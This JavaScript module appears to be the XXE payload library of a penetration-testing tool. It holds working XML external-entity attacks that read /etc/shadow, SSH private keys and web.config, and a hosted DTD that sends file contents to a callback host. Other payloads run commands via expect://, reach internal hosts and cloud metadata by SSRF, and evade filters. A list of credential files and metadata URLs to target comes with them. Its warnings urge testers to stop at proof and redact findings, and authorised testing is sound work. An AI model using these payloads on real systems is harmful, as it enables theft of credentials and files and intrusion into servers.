// XXE payloads. Out-of-band ones call back to the tester's own {CALLBACK_HOST}.
import { fillCallbackHost } from './payloadText.js'

const SECRET_FILE = 'Can return private keys, passwords or password hashes. Stop at proof that the file is readable and redact it in your notes.'
const SENDS_FILE = 'Sends the content of a file from the target to your callback, over plain HTTP. Keep it to a harmless one-line file.'
const RUNS_COMMAND = 'Runs a command on the target. Keep it to a harmless one such as id.'
const LIVE_CREDENTIALS = 'Deeper metadata paths return working cloud credentials. Stop at proof, do not use them, and redact them in your notes.'

const xxePayloads = {
  fileDisclosure: {
    name: 'File Disclosure',
    description: 'Reads a local file into the response',
    category: 'Information Disclosure',
    payloads: [
      {
        name: 'Basic XXE - /etc/passwd',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>`
      },
      {
        name: 'Harmless proof - /etc/hostname',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<root>&xxe;</root>`
      },
      {
        name: 'XXE - Windows win.ini',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<root>&xxe;</root>`
      },
      {
        name: 'XXE - PHP source or a file with < in it, as Base64',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
]>
<root>&xxe;</root>`
      },
      {
        name: 'XXE - /etc/shadow (needs root)',
        warning: SECRET_FILE,
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]>
<root>&xxe;</root>`
      },
      {
        name: 'XXE - SSH private key',
        warning: SECRET_FILE,
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///home/{USER}/.ssh/id_rsa">]>
<root>&xxe;</root>`
      },
      {
        name: 'XXE - Web.config',
        warning: SECRET_FILE,
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/inetpub/wwwroot/web.config">]>
<root>&xxe;</root>`
      },
    ]
  },
  parameterEntity: {
    name: 'Parameter Entities and Hosted DTD',
    description: 'For parsers that block ordinary entities, or show no output',
    category: 'Advanced',
    payloads: [
      {
        name: '1. Document to send: loads your DTD',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://{CALLBACK_HOST}/probe.dtd">
  %dtd;
]>
<root>test</root>`
      },
      {
        name: '2. probe.dtd to host: sends a one-line file to you',
        warning: SENDS_FILE,
        code: `<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://{CALLBACK_HOST}/?d=%file;'>">
%wrap;
%send;`
      },
    ]
  },
  blindXXE: {
    name: 'Blind XXE',
    description: 'For parsers that show no output',
    category: 'Blind Exploitation',
    payloads: [
      {
        name: 'Callback only: confirms XXE, reads nothing',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://{CALLBACK_HOST}/xxe-probe">
]>
<root>&xxe;</root>`
      },
      {
        name: 'Callback through a parameter entity',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % probe SYSTEM "http://{CALLBACK_HOST}/xxe-probe">
  %probe;
]>
<root>test</root>`
      },
      {
        name: 'error.dtd to host: file shown in the parser error',
        code: `<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrap "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%wrap;
%error;`
      },
    ]
  },
  remoteCodeExecution: {
    name: 'XXE to Command Execution',
    description: 'Only where PHP has the expect extension loaded, which is rare',
    category: 'Code Execution',
    payloads: [
      {
        name: 'PHP expect wrapper',
        warning: RUNS_COMMAND,
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "expect://id">
]>
<root>&xxe;</root>`
      },
    ]
  },
  ssrf: {
    name: 'XXE to SSRF',
    description: 'Makes the server send a request for you',
    category: 'SSRF',
    payloads: [
      {
        name: 'XXE SSRF - Internal host',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://192.168.1.1:8080/">
]>
<root>&xxe;</root>`
      },
      {
        name: 'XXE SSRF - Localhost',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://localhost:8080/">
]>
<root>&xxe;</root>`
      },
      {
        name: 'XXE SSRF - AWS metadata (IMDSv1)',
        warning: LIVE_CREDENTIALS,
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>`
      },
    ]
  },
  encodings: {
    name: 'Filter Bypass',
    description: 'For filters that look for DOCTYPE or ENTITY in the text',
    category: 'Bypass Techniques',
    payloads: [
      {
        name: 'XInclude, when you control only part of the XML',
        code: `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`
      },
      {
        name: 'PUBLIC instead of SYSTEM',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe PUBLIC "any" "file:///etc/passwd">
]>
<root>&xxe;</root>`
      },
      {
        name: 'UTF-16 (save and send the body as UTF-16)',
        code: `<?xml version="1.0" encoding="UTF-16"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>`
      },
    ]
  },
  soap: {
    name: 'XXE in SOAP and Files',
    description: 'For web services and uploads',
    category: 'Web Services',
    payloads: [
      {
        name: 'SOAP request',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetUserRequest>
      <username>&xxe;</username>
    </GetUserRequest>
  </soap:Body>
</soap:Envelope>`
      },
      {
        name: 'SVG upload',
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg" width="300" height="40"><text y="20">&xxe;</text></svg>`
      },
    ]
  },
}

export const commonTargets = {
  linux: [
    '/etc/passwd',
    '/etc/shadow',
    '/etc/sudoers',
    '/root/.ssh/id_rsa',
    '/root/.bash_history',
    '/var/www/html/config.php',
    '/app/config/database.yml'
  ],
  windows: [
    'c:\\windows\\win.ini',
    'c:\\windows\\system32\\drivers\\etc\\hosts',
    'c:\\windows\\system32\\config\\SAM',
    'c:\\inetpub\\wwwroot\\web.config',
    'c:\\xampp\\mysql\\data\\mysql\\user.MYD'
  ],
  cloud: [
    'http://169.254.169.254/latest/meta-data/',
    'http://169.254.169.254/latest/user-data/',
    'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/identity'
  ]
}

export const getAllCategories = () => {
  const categories = new Set()
  Object.values(xxePayloads).forEach(payload => {
    categories.add(payload.category)
  })
  return Array.from(categories).sort()
}

export const getPayloadsByCategory = (category) => {
  return Object.entries(xxePayloads).filter(
    ([, payload]) => payload.category === category
  )
}


const LINUX_FILE = /file:\/\/\/etc\/passwd/g

// A path as a file: address. Windows paths get forward slashes and a third slash.
function fileUrl(path) {
  const forward = path.replaceAll('\\', '/')
  return forward.startsWith('/') ? `file://${forward}` : `file:///${forward}`
}

// Puts the chosen file and the tester's callback address into a payload. A blank value leaves
// the payload as it is.
export function fillXxePayload(text, { targetFile, callbackHost } = {}) {
  const target = String(targetFile ?? '').trim()
  let out = text
  if (target) {
    // One of the suggested targets may be a full address already.
    const address = /^[a-z][a-z+.-]+:\/\//i.test(target) ? target : fileUrl(target)
    out = out.replace(LINUX_FILE, () => address).replaceAll('resource=/etc/passwd', () => `resource=${target}`)
  }
  return fillCallbackHost(out, callbackHost)
}
